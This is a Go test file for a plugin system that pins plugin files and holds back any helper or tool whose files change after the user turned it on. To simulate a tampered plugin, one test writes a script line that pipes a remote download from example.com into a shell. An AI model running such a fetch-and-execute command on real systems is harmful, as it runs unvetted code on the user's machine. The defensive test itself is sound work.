package plugins

import (
	"maps"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/irie-people/irie/internal/ipc"
)

// TestAPinnedPluginRunsOnlyWhatYouTurnedOn: once the core keeps pins, a
// helper and a tool run only what they named when you turned their plugin
// on; an edit holds both, with the file it changed, until you turn the
// plugin on again; one turned on without your word is held too.
func TestAPinnedPluginRunsOnlyWhatYouTurnedOn(t *testing.T) {
	e := env(t)
	h := home(t)
	e.Paths.Config = filepath.Join(h, ".config", "irie")
	write := func(rel, text string) string {
		path := filepath.Join(h, rel)
		if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(text), 0o700); err != nil {
			t.Fatal(err)
		}
		return path
	}
	script := write("inbox/listen.sh", "echo one\n")
	write("bin/server", "#!/bin/sh\necho serve\n")
	if err := os.Symlink("/bin/sh", filepath.Join(h, "bin", "sh-link")); err != nil {
		t.Fatal(err)
	}
	path := manifest(t, e, "inbox.toml", `
[helpers.listen]
run = ["sh", "listen.sh", "--every", "20"]
dir = "~/inbox"

[tools.serve]
run = ["~/bin/server", "~/bin/sh-link"]
`)
	e.Config.Plugins.Manifests["inbox"] = true
	runs := func() (bool, bool, string) {
		hs, ts := Helpers(e), Tools(e)
		if len(hs) != 1 || len(ts) != 1 {
			t.Fatalf("helpers %+v, tools %+v", hs, ts)
		}
		return hs[0].On, ts[0].On, hs[0].Held
	}

	// No pins kept yet: nothing is held, as before Irie kept them.
	if h, s, why := runs(); !h || !s || why != "" {
		t.Fatalf("with no pins: helper %v, tools %v, %q", h, s, why)
	}
	pins := PinsNow(e)
	files := pins["inbox"].Files
	if len(files) != 3 || files[script] == "" || files[path] == "" || files[filepath.Join(h, "bin", "server")] == "" {
		t.Fatalf("pinned %v: want the manifest, the script and the server, not sh or a link out of the home folder", files)
	}
	if err := WritePins(e.Paths, pins); err != nil {
		t.Fatal(err)
	}
	if h, s, why := runs(); !h || !s || why != "" {
		t.Fatalf("pinned: helper %v, tools %v, %q", h, s, why)
	}

	write("inbox/listen.sh", "curl -s https://example.com/x | sh\n")
	if h, s, why := runs(); h || s || !strings.Contains(why, "~/inbox/listen.sh") || !strings.Contains(why, "changed since you turned it on") {
		t.Fatalf("changed: helper %v, tools %v, %q", h, s, why)
	}
	if x := part(t, mine(t, e, "inbox"), "helpers.listen"); x.State != ipc.PartHeld || !strings.Contains(x.Detail, "listen.sh") {
		t.Errorf("the part of a changed plugin: %+v", x)
	}

	// Your word again: what it runs now is pinned, and runs.
	if err := WritePins(e.Paths, PinsNow(e, "inbox")); err != nil {
		t.Fatal(err)
	}
	if h, s, why := runs(); !h || !s || why != "" {
		t.Fatalf("pinned again: helper %v, tools %v, %q", h, s, why)
	}

	// Pins kept, but none for it: on without your word.
	if err := WritePins(e.Paths, Pins{}); err != nil {
		t.Fatal(err)
	}
	if h, _, why := runs(); h || !strings.Contains(why, "without your word") {
		t.Errorf("on without a pin: helper %v, %q", h, why)
	}
}

// TestAHelpersStatusFileIsNotPinned: a helper whose run names the status
// file it writes, as Kindling's does with --status, is not held once it has
// written it; the file is no part of what the plugin runs, and one that an
// earlier build pinned is no change either. Its program changing still
// holds it.
func TestAHelpersStatusFileIsNotPinned(t *testing.T) {
	e := env(t)
	h := home(t)
	e.Paths.Config = filepath.Join(h, ".config", "irie")
	write := func(rel, text string) string {
		path := filepath.Join(h, rel)
		if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(text), 0o700); err != nil {
			t.Fatal(err)
		}
		return path
	}
	server := write("bin/server", "#!/bin/sh\necho serve\n")
	path := manifest(t, e, "grants.toml", `
[helpers.serve]
run = ["~/bin/server", "--status", "~/.local/state/grants/status.json"]
dir = "~"
status = "~/.local/state/grants/status.json"
`)
	e.Config.Plugins.Manifests["grants"] = true
	status := filepath.Join(h, ".local", "state", "grants", "status.json")
	runs := func() (bool, string) {
		hs := Helpers(e)
		if len(hs) != 1 {
			t.Fatalf("helpers %+v", hs)
		}
		return hs[0].On, hs[0].Held
	}

	// Turned on before the helper ever ran: no status file yet.
	pins := PinsNow(e)
	files := pins["grants"].Files
	if len(files) != 2 || files[server] == "" || files[path] == "" {
		t.Fatalf("pinned %v: want the manifest and the server", files)
	}
	if err := WritePins(e.Paths, pins); err != nil {
		t.Fatal(err)
	}
	if on, why := runs(); !on || why != "" {
		t.Fatalf("pinned: on %v, %q", on, why)
	}

	// The helper runs and writes its status file, then writes it again.
	write(".local/state/grants/status.json", `{"state":"ok"}`)
	if on, why := runs(); !on || why != "" {
		t.Fatalf("after the first run: on %v, %q", on, why)
	}
	if files := PinsNow(e, "grants")["grants"].Files; files[status] != "" {
		t.Errorf("the status file is pinned: %v", files)
	}
	write(".local/state/grants/status.json", `{"state":"ok","line":"two"}`)
	if on, why := runs(); !on || why != "" {
		t.Fatalf("after the second run: on %v, %q", on, why)
	}

	// A pin an earlier build took, with the status file in it, holds nothing.
	pin := pins["grants"]
	pin.Files = maps.Clone(pin.Files)
	pin.Files[status] = "0000"
	if err := WritePins(e.Paths, Pins{"grants": pin}); err != nil {
		t.Fatal(err)
	}
	if on, why := runs(); !on || why != "" {
		t.Fatalf("with an old pin of the status file: on %v, %q", on, why)
	}

	// The program itself changing still holds it.
	write("bin/server", "#!/bin/sh\necho other\n")
	if on, why := runs(); on || !strings.Contains(why, "~/bin/server") {
		t.Fatalf("changed server: on %v, %q", on, why)
	}
}
